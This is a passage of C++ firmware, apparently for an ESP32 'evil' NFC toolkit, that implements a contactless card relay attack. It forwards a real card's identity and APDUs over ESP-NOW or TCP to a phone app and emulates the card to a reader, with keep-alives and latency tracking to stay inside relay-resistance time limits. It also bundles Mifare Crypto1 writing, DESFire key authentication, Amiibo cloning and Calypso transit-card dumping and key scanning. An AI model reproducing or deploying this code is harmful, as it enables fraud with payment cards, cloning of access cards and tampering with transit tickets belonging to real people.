  int off = (int)fidx * RLY_CHUNK;
  if (fidx < 32 && !(rly_asm_mask & (1u << fidx)) && off + plen <= (int)sizeof(rly_asm)) {
    memcpy(rly_asm + off, data + 6, plen);
    if (off + plen > rly_asm_len) rly_asm_len = off + plen;
    rly_asm_mask |= (1u << fidx);                   // count distinct fragments, not packets
  }
  uint32_t rly_full = (rly_asm_total >= 32) ? 0xFFFFFFFFu : ((1u << rly_asm_total) - 1u);
  if (rly_asm_total == 0 || rly_asm_mask != rly_full) return;  // more fragments coming

  if (type == RLY_T_IDENT) {
    int p = 0; uint8_t ul = rly_asm[p++];
    if (ul <= 10 && rly_asm_len >= ul + 5) {   // reads ul(0) + uid(1..ul) + atqa(ul+1,ul+2) + sak(ul+3) + al(ul+4): need len >= ul+5
      rly_uid_len = ul; memcpy(rly_uid, rly_asm + p, ul); p += ul;
      rly_atqa = rly_asm[p] | (rly_asm[p + 1] << 8); p += 2;
      rly_sak = rly_asm[p++];
      int al = rly_asm[p++]; if (al > 64) al = 64;
      memcpy(rly_ats, rly_asm + p, al); rly_ats_len = al;
      rly_ident_ready = true;
    }
  } else if (type == RLY_T_REQ) {
    if (rly_asm_len <= (int)sizeof(rly_req)) { memcpy(rly_req, rly_asm, rly_asm_len); rly_req_len = rly_asm_len; rly_req_seq = seq; rly_req_ready = true; }
  } else if (type == RLY_T_RESP) {
    if (rly_asm_len <= (int)sizeof(rly_resp)) { memcpy(rly_resp, rly_asm, rly_asm_len); rly_resp_len = rly_asm_len; rly_resp_seq = seq; rly_resp_ready = true; }
  }
  rly_asm_seq = (uint8_t)(seq + 1); rly_asm_mask = 0;  // force the next frame to look new (ignore late dups)
}

// ---- Transport WiFi/TCP (relay with a phone via APK) — ADDITIVE. V1 ino:51569. ----
// Does NOT affect the ESP-NOW path (dual Cardputer): active only when rly_transport==1.
// The Cardputer is the TCP server (SoftAP); the phone (APK, NFC reader) is the client.
// Same logical protocol as ESP-NOW (IDENT/REQ/RESP) but 1 TCP frame = 1 full message.
static int           rly_transport = 0;    // 0 = ESP-NOW ; 1 = TCP/WiFi (APK)
static WiFiClient    rly_tcp;               // the phone's socket
static volatile bool wifi_rx_run = false;

// Framed write [MAGIC,type,seq,lenHi,lenLo,payload]. V1 wtcp_send (ino:51577).
inline void wtcp_send(uint8_t type, uint8_t seq, const uint8_t* payload, int len) {
  if (!rly_tcp.connected()) return;
  uint8_t hdr[5] = { RLY_MAGIC, type, seq, (uint8_t)((len >> 8) & 0xFF), (uint8_t)(len & 0xFF) };
  rly_tcp.write(hdr, 5);
  if (len > 0) rly_tcp.write(payload, len);
  rly_tcp.flush();
}

// Read one full frame [MAGIC,type,seq,lenHi,lenLo,payload]. Returns payload len, or -1.
// V1 wtcp_read_frame (ino:51586).
inline int wtcp_read_frame(uint8_t* type, uint8_t* seq, uint8_t* buf, int maxlen, uint32_t to_ms) {
  uint32_t dl = millis() + to_ms; uint8_t hdr[5]; int got = 0;
  while (got < 5) {
    if (millis() > dl) return -1;
    if (rly_tcp.available()) hdr[got++] = rly_tcp.read();
    else { if (!rly_tcp.connected()) return -1; delay(1); }
  }
  if (hdr[0] != RLY_MAGIC) {
    Serial.printf("[APK-RX] BAD MAGIC %02X %02X %02X %02X %02X (expect %02X)\n",
                  hdr[0], hdr[1], hdr[2], hdr[3], hdr[4], RLY_MAGIC);
    return -1;
  }
  *type = hdr[1]; *seq = hdr[2];
  int len = (hdr[3] << 8) | hdr[4];
  if (len > maxlen) { Serial.printf("[APK-RX] len %d > max %d (type=%d)\n", len, maxlen, hdr[1]); return -1; }
  int r = 0;
  while (r < len) {
    if (millis() > dl) return -1;
    if (rly_tcp.available()) buf[r++] = rly_tcp.read();
    else { if (!rly_tcp.connected()) return -1; delay(1); }
  }
  return len;
}

// Fragmented ESP-NOW send. V1 rly_send (ino:51606). When rly_transport==1 (APK/WiFi)
// the same logical frame is routed over the TCP link (wtcp_send) instead of ESP-NOW.
inline void rly_send(uint8_t type, uint8_t seq, const uint8_t* payload, int len) {
  if (rly_transport == 1) { wtcp_send(type, seq, payload, len); return; }   // APK: route TCP
  int total = (len + RLY_CHUNK - 1) / RLY_CHUNK; if (total <= 0) total = 1;
  for (int f = 0; f < total; f++) {
    int off = f * RLY_CHUNK; int plen = len - off;
    if (plen > RLY_CHUNK) plen = RLY_CHUNK; if (plen < 0) plen = 0;
    uint8_t pkt[6 + RLY_CHUNK];
    pkt[0] = RLY_MAGIC; pkt[1] = type; pkt[2] = seq; pkt[3] = f; pkt[4] = total; pkt[5] = plen;
    if (plen > 0) memcpy(pkt + 6, payload + off, plen);
    esp_now_send(rly_bcast, pkt, 6 + plen);
    delayMicroseconds(300);
  }
}

// WiFi/ESP-NOW bring-up. V1 rly_begin (ino:51620) + the V2 RadioArbiter: ESP-NOW
// rides the WiFi STA stack, so acquire(WIFI) first, then the V1 sequence. We drop
// any saved-SSID association (WiFi.disconnect) so the channel stays pinned to
// RLY_CHAN for both units — the relay peers must share one fixed channel.
inline bool rly_begin() {
  if (rly_up) return true;
  radio().acquire(Radio::WIFI);
  WiFi.mode(WIFI_STA); WiFi.disconnect();
  esp_wifi_set_channel(RLY_CHAN, WIFI_SECOND_CHAN_NONE);
  if (esp_now_init() != ESP_OK) { radio().release(); return false; }
  esp_now_register_recv_cb(rly_on_recv);
  esp_now_peer_info_t peer = {};
  memcpy(peer.peer_addr, rly_bcast, 6); peer.channel = RLY_CHAN; peer.encrypt = false;
  esp_now_add_peer(&peer);
  rly_ident_ready = rly_req_ready = rly_resp_ready = false;
  rly_up = true; return true;
}
// V1 rly_end (ino:51632) + release the WiFi stack back to the arbiter.
inline void rly_end() {
  if (!rly_up) return;
  esp_now_unregister_recv_cb();
  esp_now_deinit();
  radio().release();
  rly_up = false;
}

// TCP RX task (APK): reads the phone's frames and fills rly_ident/rly_resp EXACTLY as
// rly_on_recv (ESP-NOW) does after reassembly — it reuses the SAME rly_* buffers, so
// relay_service_iblock runs unchanged (it waits on rly_resp_ready). V1 wifi_rx_task
// (ino:51637). Started once; idles while no client is connected and follows rly_tcp.
inline void wifi_rx_task(void* arg) {
  (void)arg;
  static uint8_t fb[1024];
  while (wifi_rx_run) {
    uint8_t type = 0, seq = 0;
    int n = wtcp_read_frame(&type, &seq, fb, sizeof(fb), 400);
    if (n < 0) { if (!rly_tcp.connected()) { delay(20); } else delay(1); continue; }
    if (type == RLY_T_IDENT) {
      int p = 0; uint8_t ul = fb[p++];
      if (ul <= 10 && n >= ul + 5) {   // same IDENT framing as the BLE path: al byte lives at index ul+4, so need n >= ul+5
        rly_uid_len = ul; memcpy(rly_uid, fb + p, ul); p += ul;
        rly_atqa = fb[p] | (fb[p + 1] << 8); p += 2;
        rly_sak = fb[p++];
        int al = fb[p++]; if (al > 64) al = 64;
        memcpy(rly_ats, fb + p, al); rly_ats_len = al;
        rly_ident_ready = true;
        Serial.printf("[APK-RX] IDENT OK uid_len=%d sak=%02X atqa=%04X ats=%d -> ident_ready\n",
                      rly_uid_len, rly_sak, rly_atqa, rly_ats_len);
      } else {
        Serial.printf("[APK-RX] IDENT REJECTED ul=%d n=%d (need ul<=10 && n>=ul+4)\n", ul, n);
      }
    } else if (type == RLY_T_RESP) {
      if (n <= (int)sizeof(rly_resp)) { memcpy(rly_resp, fb, n); rly_resp_len = n; rly_resp_seq = seq; rly_resp_ready = true; }
    }
  }
  vTaskDelete(NULL);
}

// ---- App-opener captive-portal helpers (APK path). V1 httpReadLine (ino:6127) +
// adConnectivityResponse (ino:39396), kept self-contained so the port stays in one file.
inline String rly_httpReadLine(WiFiClient& c, uint32_t to_ms) {
  String s; s.reserve(128);
  uint32_t t0 = millis();
  while (millis() - t0 < to_ms) {
    while (c.available()) { char ch = c.read(); s += ch; if (ch == '\n') return s; }
    delay(1);
  }
  return s;
}
// Connectivity-probe answers so the OS marks the network "validated" once the APK is in.
inline String rly_connectivityResponse(const String& uri) {
  if (uri == "/wpad.dat") {
    const char* pac = "function FindProxyForURL(url, host) { return \"DIRECT\"; }";
    return String("HTTP/1.1 200 OK\r\nContent-Type: application/x-ns-proxy-autoconfig\r\nContent-Length: ")
           + String(strlen(pac)) + "\r\nConnection: close\r\n\r\n" + pac;
  }
  if (uri == "/connecttest.txt")
    return "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 22\r\nConnection: close\r\n\r\nMicrosoft Connect Test";
  if (uri == "/ncsi.txt")
    return "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 14\r\nConnection: close\r\n\r\nMicrosoft NCSI";
  if (uri == "/fwlink" || uri.startsWith("/fwlink/"))
    return "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: 2\r\nConnection: close\r\n\r\nOK";
  if (uri == "/generate_204" || uri == "/gen_204")
    return "HTTP/1.1 204 No Content\r\nConnection: close\r\n\r\n";
  if (uri == "/hotspot-detect.html" || uri == "/library/test/success.html")
    return "HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: 68\r\nConnection: close\r\n\r\n<HTML><HEAD><TITLE>Success</TITLE></HEAD><BODY>Success</BODY></HTML>";
  if (uri == "/success.txt" || uri == "/check_network_status.txt")
    return "HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: 7\r\nConnection: close\r\n\r\nsuccess";
  return "";
}

// Build the ATS B presents to the reader: prefer the cloned one but force FWI=14
// (~4.9s FWT) so the S(WTX) keep-alive covers the ESP-NOW round trip. Falls back to
// a generic ISO-DEP ATS. V1 nfc_build_emul_ats (ino:51662).
inline int nfc_build_emul_ats(uint8_t* out) {
  if (rly_ats_len >= 2 && rly_ats_len <= 64) {
    memcpy(out, rly_ats, rly_ats_len);
    uint8_t t0 = out[1]; int idx = 2;
    if (t0 & 0x40) idx++;                              // skip TA1
    if (t0 & 0x20) { if (idx < rly_ats_len) out[idx] = 0xE0 | (out[idx] & 0x0F); } // TB1: FWI=14
    return rly_ats_len;
  }
  static const uint8_t defats[5] = {0x05, 0x78, 0x80, 0xE0, 0x00}; // TL,T0,TA1,TB1(FWI14),TC1
  memcpy(out, defats, 5); return 5;
}

// ================= VirtCard cross-test profiles (no real card needed) =================
// Each profile presents a distinct identity (UID/ATQA/SAK/ATS) and canned APDU
// responses, to cross-test emulation + relay against several card technologies
// without owning them. V1 ino:51674.
#define VC_NPROF 4
inline const char* vcard_name(int p) {
  switch (((p % VC_NPROF) + VC_NPROF) % VC_NPROF) {
    case 0:  return "Mifare 1K";
    case 1:  return "DESFire EV1";
    case 2:  return "EMV Visa (tx)";
    default: return "BigBlob 512B";
  }
}
// Build IDENT payload {uid_len, uid[], atqa_lo, atqa_hi, sak, ats_len, ats[]}. V1 ino:51687.
inline int vcard_ident(int p, uint8_t* id) {
  p = ((p % VC_NPROF) + VC_NPROF) % VC_NPROF;
  static const uint8_t u_mf[4] = {0xDE, 0xAD, 0xBE, 0xEF};
  static const uint8_t u_df[7] = {0x04, 0xDE, 0x5F, 0x12, 0x34, 0x56, 0x78};
  static const uint8_t u_ev[4] = {0x11, 0x22, 0x33, 0x44};
  static const uint8_t u_bb[7] = {0x08, 0xB1, 0x9B, 0x10, 0x20, 0x30, 0x40};
  static const uint8_t ats_df[6] = {0x06, 0x75, 0x77, 0x81, 0x02, 0x80};
  static const uint8_t ats_e[5]  = {0x05, 0x78, 0x80, 0xE0, 0x00};
  const uint8_t* uid; int ul; uint16_t atqa; uint8_t sak; const uint8_t* ats; int al;
  switch (p) {
    case 0:  uid = u_mf; ul = 4; atqa = 0x0004; sak = 0x08; ats = nullptr; al = 0; break; // Mifare (no ISO-DEP)
    case 1:  uid = u_df; ul = 7; atqa = 0x0344; sak = 0x20; ats = ats_df;  al = 6; break; // DESFire EV1
    case 2:  uid = u_ev; ul = 4; atqa = 0x0004; sak = 0x20; ats = ats_e;   al = 5; break; // EMV Visa
    default: uid = u_bb; ul = 7; atqa = 0x0344; sak = 0x20; ats = ats_e;   al = 5; break; // BigBlob
  }
  int n = 0;
  id[n++] = ul; memcpy(id + n, uid, ul); n += ul;
  id[n++] = atqa & 0xFF; id[n++] = (atqa >> 8) & 0xFF; id[n++] = sak;
  id[n++] = al; if (al) { memcpy(id + n, ats, al); n += al; }
  return n;
}
// Fully synthetic EMV (Visa) card — 100% FICTITIOUS data. Completes the contactless
// flow (PPSE -> SELECT AID -> GPO -> READ RECORD -> GENERATE AC) so a lab terminal
// runs a transaction; the cryptogram (9F26) is NOT valid -> declined by any real
// issuer. Lab/PM3 only. V1 emv_full_response (ino:51712).
inline int emv_full_response(const uint8_t* apdu, int alen, uint8_t* out) {
  if (alen < 2) { out[0] = 0x6D; out[1] = 0x00; return 2; }
  uint8_t ins = apdu[1];
  if (ins == 0xA4) {                                   // SELECT: PPSE vs AID by first data byte
    uint8_t d0 = (alen >= 6) ? apdu[5] : 0;
    if (d0 == 0x32) {                                  // "2PAY.SYS.DDF01" -> PPSE FCI
      static const uint8_t ppse[] = {
        0x6F, 0x23, 0x84, 0x0E, 0x32, 0x50, 0x41, 0x59, 0x2E, 0x53, 0x59, 0x53, 0x2E, 0x44, 0x44, 0x46,
        0x30, 0x31, 0xA5, 0x11, 0xBF, 0x0C, 0x0E, 0x61, 0x0C, 0x4F, 0x07, 0xA0, 0x00, 0x00, 0x00, 0x03,
        0x10, 0x10, 0x87, 0x01, 0x01, 0x90, 0x00 };
      memcpy(out, ppse, sizeof(ppse)); return (int)sizeof(ppse);
    }
    static const uint8_t aidfci[] = {                  // SELECT AID -> app FCI
      0x6F, 0x1B, 0x84, 0x07, 0xA0, 0x00, 0x00, 0x00, 0x03, 0x10, 0x10, 0xA5, 0x10,
      0x50, 0x0B, 0x56, 0x49, 0x53, 0x41, 0x20, 0x43, 0x52, 0x45, 0x44, 0x49, 0x54, 0x87, 0x01, 0x01,
      0x90, 0x00 };
    memcpy(out, aidfci, sizeof(aidfci)); return (int)sizeof(aidfci);
  }
  if (ins == 0xA8) {                                   // GET PROCESSING OPTIONS: AIP + AFL
    static const uint8_t gpo[] = { 0x80, 0x06, 0x00, 0x00, 0x08, 0x01, 0x01, 0x00, 0x90, 0x00 };
    memcpy(out, gpo, sizeof(gpo)); return (int)sizeof(gpo);
  }
  if (ins == 0xB2) {                                   // READ RECORD: Track2, PAN, name, expiry, CDOL1/2
    static const uint8_t rec[] = {
      0x70, 0x57,
      0x57, 0x10, 0x41, 0x11, 0x11, 0x11, 0x11, 0x11, 0x11, 0x11, 0xD3, 0x01, 0x22, 0x01, 0x00, 0x00, 0x00, 0x0F,
      0x5A, 0x08, 0x41, 0x11, 0x11, 0x11, 0x11, 0x11, 0x11, 0x11,
      0x5F, 0x24, 0x03, 0x30, 0x12, 0x31,
      0x5F, 0x20, 0x0F, 0x46, 0x49, 0x43, 0x54, 0x49, 0x54, 0x49, 0x4F, 0x55, 0x53, 0x20, 0x43, 0x41, 0x52, 0x44,
      0x5F, 0x34, 0x01, 0x00,
      0x8C, 0x15, 0x9F, 0x02, 0x06, 0x9F, 0x03, 0x06, 0x9F, 0x1A, 0x02, 0x95, 0x05, 0x5F, 0x2A, 0x02, 0x9A, 0x03, 0x9C, 0x01, 0x9F, 0x37, 0x04,
      0x8D, 0x06, 0x91, 0x0A, 0x8A, 0x02, 0x95, 0x05,
      0x90, 0x00 };
    memcpy(out, rec, sizeof(rec)); return (int)sizeof(rec);
  }
  if (ins == 0xAE) {                                   // GENERATE AC: fictitious cryptogram (TC)
    static const uint8_t ac[] = {
      0x77, 0x1E,
      0x9F, 0x27, 0x01, 0x40,
      0x9F, 0x36, 0x02, 0x00, 0x01,
      0x9F, 0x26, 0x08, 0x11, 0x22, 0x33, 0x44, 0x55, 0x66, 0x77, 0x88,
      0x9F, 0x10, 0x07, 0x06, 0x01, 0x0A, 0x03, 0xA0, 0x00, 0x00,
      0x90, 0x00 };
    memcpy(out, ac, sizeof(ac)); return (int)sizeof(ac);
  }
  out[0] = 0x90; out[1] = 0x00; return 2;              // default OK
}
// Build a canned response for an APDU under profile p. V1 vcard_response (ino:51766).
inline int vcard_response(int p, const uint8_t* apdu, int alen, uint8_t* out) {
  p = ((p % VC_NPROF) + VC_NPROF) % VC_NPROF;
  if (p == 1) {                                        // DESFire-ish: 16-byte blob + 91 00 (OK)
    for (int i = 0; i < 16; i++) out[i] = 0xD0 + (i & 0x0F);
    out[16] = 0x91; out[17] = 0x00; return 18;
  }
  if (p == 2) return emv_full_response(apdu, alen, out);   // EMV Visa: full synthetic transaction
  if (p == 3) {                                        // BigBlob 512B: ESP-NOW frag + ISO-DEP chaining
    for (int i = 0; i < 510; i++) out[i] = (uint8_t)(i & 0xFF);
    out[510] = 0x90; out[511] = 0x00; return 512;
  }
  out[0] = 0xCA; out[1] = 0xFE; out[2] = 0x90; out[3] = 0x00; return 4; // Mifare fallback marker
}

// ---- Relay log (B side): buffered in RAM, flushed to SD on EXIT only ----
// ZERO SD writes during the transaction (an SD write ~10-40ms would blow the
// terminal's time budget); during APDUs we only RAM-append (us). V1 ino:51784.
static char* g_rlog = nullptr;
static int   g_rlog_len = 0;
static const int G_RLOG_CAP = 48000;
inline void rlog_begin() {
  if (!g_rlog) g_rlog = (char*)malloc(G_RLOG_CAP);
  g_rlog_len = 0;
  if (g_rlog) g_rlog_len = snprintf(g_rlog, G_RLOG_CAP, "\n===== relay session t0=%lums =====\n", millis());
}
inline void rlog(const char* fmt, ...) {
  if (!g_rlog || g_rlog_len >= G_RLOG_CAP - 300) return;
  int avail = G_RLOG_CAP - g_rlog_len;
  va_list ap; va_start(ap, fmt);
  int n = vsnprintf(g_rlog + g_rlog_len, avail, fmt, ap);
  va_end(ap);
  if (n < 0) n = 0;
  if (n >= avail) n = avail - 1;   // truncated -> only count what was written
  g_rlog_len += n;
}
inline void rlog_hex(const uint8_t* b, int len) {
  if (!g_rlog) return;
  for (int i = 0; i < len && g_rlog_len < G_RLOG_CAP - 4; i++)
    g_rlog_len += snprintf(g_rlog + g_rlog_len, G_RLOG_CAP - g_rlog_len, "%02X", b[i]);
}
// V1 flushed with raw evilFS().open/FILE_APPEND; V2 routes SD through storage().
inline void rlog_flush_sd() {
  if (!g_rlog || g_rlog_len <= 0) return;
  g_rlog[g_rlog_len < G_RLOG_CAP ? g_rlog_len : G_RLOG_CAP - 1] = 0;
  storage().appendLine("/evil/nfc/relay_log.txt", String(g_rlog));
  g_rlog_len = 0;
}

// Service one reader I-block (B side): reassemble a reader-CHAINED command (ACK each
// fragment), relay the full APDU to A over ESP-NOW (S(WTX) keep-alive while waiting),
// then send the card's response back to the reader (chained if it exceeds the reader
// FSD). Records round-trip latency for the RRP budget check. V1 relay_service_iblock
// (ino:51818). Uses the emul_* / emul_tx_isodep primitives defined above.
inline void relay_service_iblock(uint8_t* frame, int fn, uint8_t* seq, int* relayed, int* wtx_sent) {
  uint8_t cmd_buf[600]; int clen = 0;
  uint8_t lpcb = frame[0]; int cn = fn;
  while (true) {                                   // reader-side chaining reception
    int off = 1; if (lpcb & 0x08) off++; if (lpcb & 0x04) off++;
    // The ST25R3916 FIFO keeps the 2-byte CRC at the end of the frame: strip it,
    // else the relayed APDU is 2 bytes too long -> the card answers 6700.
    int plen = cn - off - 2; if (plen < 0) plen = 0;
    if (clen + plen <= (int)sizeof(cmd_buf)) { memcpy(cmd_buf + clen, frame + off, plen); clen += plen; }
    if (!(lpcb & 0x10)) break;                     // M=0 -> command complete
    uint8_t rack = 0xA2 | (lpcb & 0x01);           // R(ACK) this fragment
    emul_tx(&rack, 1);
    uint8_t irq = 0; cn = emul_poll(frame, 320, 500, &irq);
    if (cn < 1) return;                            // chaining broke
    lpcb = frame[0];
  }
  uint8_t last_bn = lpcb & 0x01;
  int cid = (lpcb & 0x08) ? frame[1] : -1;
  (*seq)++; rly_resp_ready = false;
  rly_send(RLY_T_REQ, *seq, cmd_buf, clen);
  unsigned long tt = millis(), wtxt = tt; bool have = false;
  while (millis() - tt < 5000) {
    if (rly_resp_ready && rly_resp_seq == *seq) { have = true; break; }
    if (millis() - wtxt > 40) {                    // keep reader alive during A round-trip
      uint8_t w[2] = {0xF2, 0x0A}; emul_tx(w, 2); if (wtx_sent) (*wtx_sent)++;
      uint8_t tmp[64]; uint8_t i2 = 0; emul_poll(tmp, sizeof(tmp), 50, &i2);
      wtxt = millis();
    }
    delay(1);
  }
  unsigned long rtt = millis() - tt;               // latency instrumentation (vs RRP budget)
  g_last_rtt = rtt; if (rtt > g_max_rtt) g_max_rtt = rtt; g_sum_rtt += rtt; g_rtt_n++;
  if (have) emul_tx_isodep(rly_resp, rly_resp_len, last_bn, cid);
  else { uint8_t sw[2] = {0x6F, 0x00}; emul_tx_isodep(sw, 2, last_bn, cid); }
  if (relayed) (*relayed)++;
  if (RLY_DEBUG) Serial.printf("[RLY] cmd=%dB resp=%dB rtt=%lums max=%lums\n", clen, have ? rly_resp_len : 2, rtt, g_max_rtt);
  rlog("[%lu] REQ(%d) ", millis(), clen); rlog_hex(cmd_buf, clen);
  if (have) { rlog(" -> RESP(%d) ", rly_resp_len); rlog_hex(rly_resp, rly_resp_len); }
  else      { rlog(" -> RESP 6F00 (timeout A)"); }
  rlog(" | rtt=%lums\n", rtt);
}

// ===== Round-2 deep-mirror: vendored V1 card-tech headers =====
// Included INSIDE namespace nfc_hat so they bind directly to the V2 ST25R3916
// driver + Crypto1 state above. v1_shim.h maps the V1 driver API (nfc_transceive /
// nfc_rr / nfc_emul_* / nfc_transceive_apdu / calypso::caly_isob_*) onto V2's
// names; the rest keep their high-level logic byte-exact vs V1 source.
#include "vendor/v1_shim.h"          // V1->V2 driver aliases + NfcCardInfo + calypso shim
#include "vendor/nfc_mifare_write.h" // Crypto1 encrypted WRITE + auth_crypto1_cmd + load_any_dump
#include "vendor/nfc_st25tb.h"       // ST25TB / SRIX read/write/restore/tear (st25tb::)
#include "vendor/nfc_amiibo.h"       // Amiibo NTAG215 emulate + clone
#include "vendor/nfc_desfire.h"      // DESFire enumerate + auth DES/3DES/AES (df_*)

// ===== Vendored V1 Calypso infrastructure (firmwares/src/nfc_calypso.h) =====
// Drives the headless `nfcb` console (calypsoSerialConsole) and the Calypso
// crypto-recon paths of the `nfc` console (getchallenge/session/keyscan/sv/dump),
// byte-exact vs V1. caly_isob_begin/end are provided by v1_shim.h above (same
// ISO-B bring-up V2's on-screen modeCalypso already uses); everything else here
// is a verbatim port of V1's calypso:: namespace, re-bound to V2's driver via the
// nfc_* aliases in v1_shim.h. The V2 nfc_hat:: caly_* helpers (different names/
// signatures) are untouched: these live in the nested calypso:: namespace.
inline uint8_t nfc_rr_b(uint8_t reg)              { return rr_b(reg); }        // space-B read  (V1 nfc_rr_b)
inline void    nfc_wr_b(uint8_t reg, uint8_t val) { wr_b(reg, val); }          // space-B write (V1 nfc_wr_b)
static const uint8_t NFC_CMD_UNMASK_RX = 0xD1;   // ST25R3916 "unmask receive data" (V1 ino:49227)
// V1 MIFARE write/auth names -> V2 vendor (nfc_mifare_write.h) for the `nfc write` subcmd.
inline bool nfc_mifare_write_block(uint8_t block, const uint8_t* d16) { return mifare_write_block(block, d16); }
inline bool nfc_mifare_auth_crypto1_cmd(const NfcCardInfo& c, uint8_t blk, const uint8_t* k6, uint8_t ab) { return auth_crypto1_cmd(c, blk, k6, ab); }

namespace calypso {

// ---- AIDs -----------------------------------------------------------------
static const uint8_t AID_1TIC[]  = {0x31,0x54,0x49,0x43,0x2E,0x49,0x43,0x41};        // "1TIC.ICA"
static const uint8_t AID_APP2[]  = {0xA0,0x00,0x00,0x02,0x91,0xA0,0x00,0x00,0x01,0x91,0x02};

// ---- Intercode SFIs (Intercode billettique FR) ----------------------------
#define CALY_SFI_ICC      0x02   // ICC / issuing data
#define CALY_SFI_ENV      0x07   // Environment (version, country, region)
#define CALY_SFI_EVENTS   0x08   // Validation journal (trips)
#define CALY_SFI_CONTRACT 0x09   // Contracts (tickets / season passes)
#define CALY_SFI_LOAD     0x17   // Load history (BCD dates)

struct Trip {                 // one Event-journal record (SFI 0x08), decoded
  uint32_t day; uint16_t minute; bool valid;   // Intercode: day since 1997-01-01, minute of day
  uint8_t  ec;        bool has_ec;     // EventCode (transport<<4 | transition)
  uint8_t  prov;      bool has_prov;    // service provider / operator
  uint16_t loc;       bool has_loc;     // location id (stop/station)
  uint16_t line;      bool has_line;    // route/line number
  uint8_t  cptr;      bool has_cptr;    // contract pointer (which contract slot)
  uint8_t  result;    bool has_result;  // 0 = OK, else rejected
};

struct Contract {             // one Contracts record (SFI 0x09/0x06), common fields
  bool     present;
  uint8_t  provider;
  uint16_t tariff;
  uint32_t startDate, endDate;   // days since 1997-01-01 (0 = absent)
  uint8_t  status;               // 0 unused, 1 in-use, 0xFF expired
  bool     raw_nonempty;
};

struct CalypsoCard {
  bool     ok;              // card activated at layer 4
  uint8_t  pupi[4];         // ISO-B PUPI (== low 4 bytes of the chip id)
  uint8_t  fsci;            // max frame size code from ATQB ProtInfo
  bool     app_present;     // 1TIC.ICA selected (9000)
  bool     app2_present;    // dormant 2nd Calypso app present
  uint8_t  chip[4];         // chip id (from ICC file, confirms PUPI)
  uint16_t country;         // 0x0250 = France
  bool     icc_ok;
  // environment (SFI 0x07)
  bool     env_ok;
  uint32_t networkId;       // country<<12 | network
  uint8_t  env_version;
  uint32_t env_validEnd;    // days since 1997-01-01
  int      ntrips;
  Trip     trips[8];
  int      ncontracts;      // non-empty count
  Contract contracts[8];    // decoded (SFI 0x09 then 0x06)
  int      ncontract_rec;
  // --- completeness extras: raw capture + best-effort decode -----------------
  uint8_t  icc_raw[32];  int icc_len;          // full ICC record (chip/country/mfg data)
  uint8_t  startup[7];   bool startup_ok;      // Calypso FCI startup information (7 bytes)
  bool     holder_ok;    uint8_t holder_raw[32]; int holder_len;  // SFI 07 rec2+ personalization
  int      nload;        uint8_t load_raw[3][24]; int load_len[3];// SFI 17 load/sale history
  bool     counter_ok;   uint8_t counter_raw[32]; int counter_len; uint32_t counter_val; // SFI 19
};

// ---- low-level ISO-B layer-4 activation -----------------------------------
static uint8_t caly_atqb[16]; static int caly_atqb_len = 0;
// NB: caly_isob_begin()/caly_isob_end() come from v1_shim.h (reopened namespace).

// REQB -> ATQB. Reader must already be in ISO-B mode (caly_isob_begin). Fills pupi + fsci.
static bool caly_reqb(uint8_t pupi[4], uint8_t* fsci) {
  uint8_t reqb[3] = { 0x05, 0x00, 0x00 };      // APf, AFI=all, PARAM (REQB, 1 slot)
  int rl = 0;
  uint8_t* rx = nfc_transceive(reqb, 3, &rl, 60);
  if (!rx || rl < 12 || rx[0] != 0x50) return false;
  memcpy(pupi, rx + 1, 4);
  if (fsci) *fsci = (rl >= 11) ? (rx[10] >> 4) : 8;
  caly_atqb_len = (rl < (int)sizeof(caly_atqb)) ? rl : (int)sizeof(caly_atqb);
  memcpy(caly_atqb, rx, caly_atqb_len);
  return true;
}

// ATTRIB: move the PICC into layer 4 (ISO-DEP).
static bool caly_attrib(const uint8_t pupi[4], uint8_t fsci) {
  (void)fsci;
  uint8_t a[9] = { 0x1D, pupi[0], pupi[1], pupi[2], pupi[3], 0x00, 0x08, 0x01, 0x00 };
  int rl = 0;
  uint8_t* rx = nfc_transceive(a, 9, &rl, 300);
  if (!rx || rl < 1) return false;
  nfc_i_block_num = 0;                               // fresh ISO-DEP session
  return true;
}

// SELECT by AID. Returns true on SW=9000; copies FCI (minus SW) to out/olen,
// clamped to omax so a hostile card's oversized response cannot overrun out.
static bool caly_select(const uint8_t* aid, int alen, uint8_t* out = nullptr, int* olen = nullptr, int omax = 0) {
  uint8_t apdu[32]; int n = 0;
  if (alen < 0 || alen > (int)sizeof(apdu) - 6) { if (olen) *olen = 0; return false; }
  apdu[n++] = 0x00; apdu[n++] = 0xA4; apdu[n++] = 0x04; apdu[n++] = 0x00;
  apdu[n++] = (uint8_t)alen;
  memcpy(apdu + n, aid, alen); n += alen;
  apdu[n++] = 0x00;                                  // Le
  int rl = 0;
  uint8_t* rx = nfc_transceive_apdu(apdu, n, &rl, 600);
  if (!rx || rl < 2) { if (olen) *olen = 0; return false; }
  uint16_t sw = ((uint16_t)rx[rl - 2] << 8) | rx[rl - 1];
  if (out && olen) { int p = rl - 2; if (p > omax) p = omax; memcpy(out, rx, p); *olen = p; }
  return sw == 0x9000;
}

// READ RECORD (SFI<<3|4). Returns payload length (>=0), or -(SW) on APDU error, or -1 transport.
static int caly_read(uint8_t sfi, uint8_t rec, uint8_t* out, int omax) {
  uint8_t apdu[5] = { 0x00, 0xB2, rec, (uint8_t)((sfi << 3) | 4), 0x00 };
  int rl = 0;
  uint8_t* rx = nfc_transceive_apdu(apdu, 5, &rl, 600);
  if (!rx || rl < 2) return -1;
  uint16_t sw = ((uint16_t)rx[rl - 2] << 8) | rx[rl - 1];
  if (sw != 0x9000) return -(int)sw;
  int plen = rl - 2; if (plen > omax) plen = omax;
  memcpy(out, rx, plen);
  return plen;
}

// ---- Intercode decode -----------------------------------------------------
static void caly_decode_trip(const uint8_t* rec, int len, Trip* t) {
  t->valid = false;
  if (len < 4) return;
  uint32_t v = ((uint32_t)rec[0] << 24) | ((uint32_t)rec[1] << 16) |
               ((uint32_t)rec[2] << 8) | rec[3];
  t->day    = (v >> 18) & 0x3FFF;
  t->minute = (v >> 7)  & 0x07FF;
  if (t->day == 0x3FFF || (rec[0] == 0xFF && rec[1] == 0xFF)) return;
  if (t->day == 0) return;
  t->valid = true;
}

static bool caly_leap(int y) { return (y % 4 == 0 && y % 100 != 0) || (y % 400 == 0); }

static void caly_days_to_date(uint32_t days, int* Y, int* M, int* D) {
  int y = 1997;
  while (true) { uint32_t dy = caly_leap(y) ? 366 : 365; if (days < dy) break; days -= dy; y++; }
